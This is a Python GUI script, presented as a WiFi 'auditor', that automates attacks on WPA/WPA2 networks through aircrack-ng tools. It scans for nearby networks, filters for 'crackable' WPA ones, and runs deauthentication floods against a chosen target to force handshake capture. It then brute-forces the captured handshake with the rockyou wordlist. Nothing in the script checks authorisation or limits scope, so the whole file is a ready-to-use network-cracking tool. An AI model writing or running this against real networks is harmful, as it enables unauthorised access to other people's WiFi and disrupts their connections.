#!/usr/bin/env python3
# wifi-auditor-gui.py - Visual WiFi security assessment tool

import tkinter as tk
from tkinter import ttk, scrolledtext, messagebox, filedialog
import subprocess
import re
import time
import threading
import os
import csv
from collections import defaultdict

class WiFiAuditorGUI:
    def __init__(self, root):
        self.root = root
        self.root.title("WiFi Auditor Pro v2.0")
        self.root.geometry("900x700")
        self.root.configure(bg='#1a1a1a')
        
        self.interface = tk.StringVar(value="wlan0")
        self.networks = {}
        self.monitor_iface = None
        self.running = False
        
        self.setup_gui()
    
    def setup_gui(self):
        # Style
        style = ttk.Style()
        style.theme_use('clam')
        style.configure('TNotebook', background='#2d2d2d')
        style.configure('TFrame', background='#1a1a1a')
        
        # Main notebook
        notebook = ttk.Notebook(self.root)
        notebook.pack(fill='both', expand=True, padx=10, pady=10)
        
        # Scan tab
        self.scan_frame = ttk.Frame(notebook)
        notebook.add(self.scan_frame, text="📡 Scan Networks")
        self.setup_scan_tab()
        
        # Attack tab  
        self.attack_frame = ttk.Frame(notebook)
        notebook.add(self.attack_frame, text="⚡ Attack")
        self.setup_attack_tab()
        
        # Crack tab
        self.crack_frame = ttk.Frame(notebook)
        notebook.add(self.crack_frame, text="🔓 Crack")
        self.setup_crack_tab()
        
        # Console tab
        self.console_frame = ttk.Frame(notebook)
        notebook.add(self.console_frame, text="📋 Console")
        self.setup_console_tab()
    
    def setup_scan_tab(self):
        # Interface selection
        ttk.Label(self.scan_frame, text="Interface:").pack(pady=5)
        iface_frame = ttk.Frame(self.scan_frame)
        iface_frame.pack(pady=5)
        ttk.Entry(iface_frame, textvariable=self.interface, width=15).pack(side='left')
        ttk.Button(iface_frame, text="Detect", command=self.detect_interfaces).pack(side='left', padx=5)
        
        # Scan controls
        control_frame = ttk.Frame(self.scan_frame)
        control_frame.pack(pady=10)
        ttk.Button(control_frame, text="🔍 Start Scan (30s)", 
                  command=lambda: self.start_scan(30)).pack(side='left', padx=5)
        ttk.Button(control_frame, text="🔍 Long Scan (120s)", 
                  command=lambda: self.start_scan(120)).pack(side='left', padx=5)
        ttk.Button(control_frame, text="🧹 Refresh", 
                  command=self.refresh_networks).pack(side='left', padx=5)
        
        # Progress bar
        self.scan_progress = ttk.Progressbar(self.scan_frame, mode='indeterminate')
        self.scan_progress.pack(fill='x', padx=20, pady=5)
        
        # Networks treeview
        columns = ('ESSID', 'BSSID', 'Channel', 'Encryption', 'Power', 'Clients')
        self.networks_tree = ttk.Treeview(self.scan_frame, columns=columns, show='headings', height=15)
        
        for col in columns:
            self.networks_tree.heading(col, text=col)
            self.networks_tree.column(col, width=120)
        
        # Scrollbars
        v_scroll = ttk.Scrollbar(self.scan_frame, orient='vertical', command=self.networks_tree.yview)
        h_scroll = ttk.Scrollbar(self.scan_frame, orient='horizontal', command=self.networks_tree.xview)
        self.networks_tree.configure(yscrollcommand=v_scroll.set, xscrollcommand=h_scroll.set)
        
        self.networks_tree.pack(side='left', fill='both', expand=True, padx=(10,0), pady=10)
        v_scroll.pack(side='right', fill='y', pady=10)
        h_scroll.pack(side='bottom', fill='x', padx=10)
        
        # Target selection
        ttk.Button(self.scan_frame, text="🎯 Select Target", 
                  command=self.select_target).pack(pady=5)
    
    def setup_attack_tab(self):
        ttk.Label(self.attack_frame, text="Target Info", font=('Arial', 12, 'bold')).pack(pady=10)
        
        self.target_info = scrolledtext.ScrolledText(self.attack_frame, height=4, width=80)
        self.target_info.pack(pady=10, padx=20, fill='x')
        
        btn_frame = ttk.Frame(self.attack_frame)
        btn_frame.pack(pady=20)
        
        ttk.Button(btn_frame, text="🚀 Capture Handshake (60s)", 
                  command=self.capture_handshake_gui).pack(side='left', padx=10)
        ttk.Button(btn_frame, text="📡 Monitor Mode", 
                  command=self.monitor_mode_gui).pack(side='left', padx=10)
        
        self.attack_progress = ttk.Progressbar(self.attack_frame, mode='indeterminate')
        self.attack_progress.pack(fill='x', padx=20, pady=10)
    
    def setup_crack_tab(self):
        ttk.Label(self.crack_frame, text="Crack Handshake", font=('Arial', 12, 'bold')).pack(pady=10)
        
        file_frame = ttk.Frame(self.crack_frame)
        file_frame.pack(pady=5)
        self.cap_file = tk.StringVar()
        ttk.Entry(file_frame, textvariable=self.cap_file, width=50).pack(side='left')
        ttk.Button(file_frame, text="📂 Browse", 
                  command=self.browse_cap).pack(side='left', padx=5)
        
        wordlist_frame = ttk.Frame(self.crack_frame)
        wordlist_frame.pack(pady=5)
        self.wordlist_path = tk.StringVar(value="/usr/share/wordlists/rockyou.txt")
        ttk.Entry(wordlist_frame, textvariable=self.wordlist_path, width=50).pack(side='left')
        ttk.Button(wordlist_frame, text="📂 Browse", 
                  command=self.browse_wordlist).pack(side='left', padx=5)
        
        ttk.Button(self.crack_frame, text="🔓 START CRACKING", 
                  command=self.crack_handshake_gui).pack(pady=20)
        
        self.crack_progress = ttk.Progressbar(self.crack_frame, mode='determinate', length=400)
        self.crack_progress.pack(fill='x', padx=20, pady=10)
        
        self.crack_output = scrolledtext.ScrolledText(self.crack_frame, height=10)
        self.crack_output.pack(pady=10, padx=20, fill='both', expand=True)
    
    def setup_console_tab(self):
        self.console = scrolledtext.ScrolledText(self.console_frame, height=25, bg='#0d1b2a')
        self.console.pack(fill='both', expand=True, padx=10, pady=10)
        self.log("WiFi Auditor Pro Ready! Select interface and start scanning...")
    
    def log(self, message):
        """Log to console tab"""
        self.console.insert(tk.END, f"[{time.strftime('%H:%M:%S')}] {message}\n")
        self.console.see(tk.END)
        self.root.update_idletasks()
    
    def detect_interfaces(self):
        """Auto-detect wireless interfaces"""
        try:
            result = subprocess.run(["iwconfig"], capture_output=True, text=True)
            interfaces = re.findall(r'^(\w+)', result.stdout, re.MULTILINE)
            wifi_ifaces = [iface for iface in interfaces if 'wlan' in iface or 'wlp' in iface]
            if wifi_ifaces:
                self.interface.set(wifi_ifaces[0])
                self.log(f"Detected interface: {wifi_ifaces[0]}")
        except:
            self.log("Could not auto-detect interfaces")
    
    def start_scan(self, duration):
        """Start network scan in thread"""
        if self.running:
            return
        self.running = True
        self.scan_progress.start()
        thread = threading.Thread(target=self._scan_thread, args=(duration,))
        thread.daemon = True
        thread.start()
    
    def _scan_thread(self, duration):
        try:
            self.log(f"Scanning on {self.interface.get()}mon for {duration}s...")
            mon_iface = self.monitor_mode()
            
            proc = subprocess.Popen(
                ["airodump-ng", mon_iface, "-w", "scan"],
                stdout=subprocess.PIPE, stderr=subprocess.STDOUT
            )
            time.sleep(duration)
            proc.terminate()
            time.sleep(2)
            
            self.parse_networks()
            self.refresh_networks()
            
        except Exception as e:
            self.log(f"Scan error: {e}")
        finally:
            self.scan_progress.stop()
            self.running = False
    
    def monitor_mode(self):
        """Enable monitor mode"""
        try:
            subprocess.run(["airmon-ng", "stop", self.interface.get()], check=True)
            subprocess.run(["airmon-ng", "start", self.interface.get()], check=True)
            self.monitor_iface = f"{self.interface.get()}mon"
            self.log(f"Monitor mode enabled: {self.monitor_iface}")
            return self.monitor_iface
        except Exception as e:
            self.log(f"Monitor mode failed: {e}")
            return None
    
    def parse_networks(self):
        """Parse scan results"""
        try:
            with open("scan-01.csv", 'r') as f:
                reader = csv.reader(f)
                self.networks = {}
                for row in reader:
                    if len(row) > 13 and row[13].strip() and row[0].strip():
                        bssid = row[0].strip()
                        essid = row[13].strip()
                        enc = row[5].strip()
                        ch = row[3].strip()
                        power = row[8].strip()
                        
                        self.networks[bssid] = {
                            'essid': essid, 'channel': ch, 
                            'enc': enc, 'power': power
                        }
        except FileNotFoundError:
            pass
    
    def refresh_networks(self):
        """Update networks table"""
        for item in self.networks_tree.get_children():
            self.networks_tree.delete(item)
        
        for bssid, info in self.networks.items():
            if "WPA" in info['enc']:  # Show crackable networks
                self.networks_tree.insert('', 'end', values=(
                    info['essid'], bssid, info['channel'], 
                    info['enc'], info['power'], "?"
                ))
    
    def select_target(self):
        """Select target from treeview"""
        selection = self.networks_tree.selection()
        if selection:
            item = self.networks_tree.item(selection[0])
            essid = item['values'][0]
            bssid = item['values'][1]
            ch = item['values'][2]
            
            self.target_info.delete(1.0, tk.END)
            self.target_info.insert(tk.END, f"Target: {essid}\nBSSID: {bssid}\nChannel: {ch}\nEncryption: WPA/WPA2")
            self.log(f"Target selected: {essid}")
    
    def capture_handshake_gui(self):
        """Capture handshake from GUI"""
        selection = self.networks_tree.selection()
        if not selection:
            messagebox.showerror("Error", "Select a target network first!")
            return
        
        item = self.networks_tree.item(selection[0])
        bssid, ch, essid = item['values'][1], item['values'][2], item['values'][0]
        
        self.attack_progress.start()
        thread = threading.Thread(target=self.capture_handshake, 
                                args=(bssid, ch, essid))
        thread.daemon = True
        thread.start()
    
    def capture_handshake(self, bssid, channel, essid):
        """Capture WPA handshake"""
        try:
            mon_iface = self.monitor_mode()
            cap_file = f"{essid.replace(' ', '_')}.cap"
            
            self.log(f"Capturing handshake: {essid} (CH {channel})")
            
            # Deauth + capture
            deauth_t = threading.Thread(target=self.deauth_attack, 
                                      args=(mon_iface, bssid, 20))
            cap_proc = subprocess.Popen([
                "airodump-ng", mon_iface, "-c", channel, 
                "-d", bssid, "-w", cap_file[:-4]
            ])
            
            deauth_t.start()
            time.sleep(60)
            cap_proc.terminate()
            deauth_t.join()
            
            self.log(f"✅ Handshake captured: {cap_file}")
            self.cap_file.set(cap_file)
            
        except Exception as e:
            self.log(f"Capture failed: {e}")
        finally:
            self.attack_progress.stop()
    
    def deauth_attack(self, iface, bssid, packets):
        subprocess.run(["aireplay-ng", "-0", str(packets), "-a", bssid, iface])
    
    def browse_cap(self):
        filename = filedialog.askopenfilename(filetypes=[("Cap files", "*.cap")])
        if filename:
            self.cap_file.set(filename)
    
    def browse_wordlist(self):
        filename = filedialog.askopenfilename(filetypes=[("Text files", "*.txt")])
        if filename:
            self.wordlist_path.set(filename)
    
    def crack_handshake_gui(self):
        """Crack from GUI"""
        cap_file = self.cap_file.get()
        wordlist = self.wordlist_path.get()
        
        if not os.path.exists(cap_file):
            messagebox.showerror("Error", "CAP file not found!")
            return
        if not os.path.exists(wordlist):
            messagebox.showerror("Error", "Wordlist not found!")
            return
        
        self.crack_progress['maximum'] = 100
        self.crack_output.delete(1.0, tk.END)
        thread = threading.Thread(target=self._crack_thread, 
                                args=(cap_file, wordlist))
        thread.daemon = True
        thread.start()
    
    def _crack_thread(self, cap_file, wordlist):
        try:
            self.log(f"Cracking {cap_file} with {wordlist}")
            proc = subprocess.Popen([
                "aircrack-ng", "-w", wordlist, cap_file
            ], stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True)
            
            while proc.poll() is None:
                line = proc.stdout.readline()
                if line:
                    if "KEY FOUND" in line:
                        self.crack_output.insert(tk.END, f"✅ PASSWORD CRACKED: {line}\n")
                    self.crack_output.insert(tk.END, line)
                    self.crack_output.see(tk.END)
            
            self.log("Cracking completed")
            
        except Exception as e:
            self.log(f"Crack failed: {e}")

if __name__ == "__main__":
    root = tk.Tk()
    app = WiFiAuditorGUI(root)
    root.mainloop()
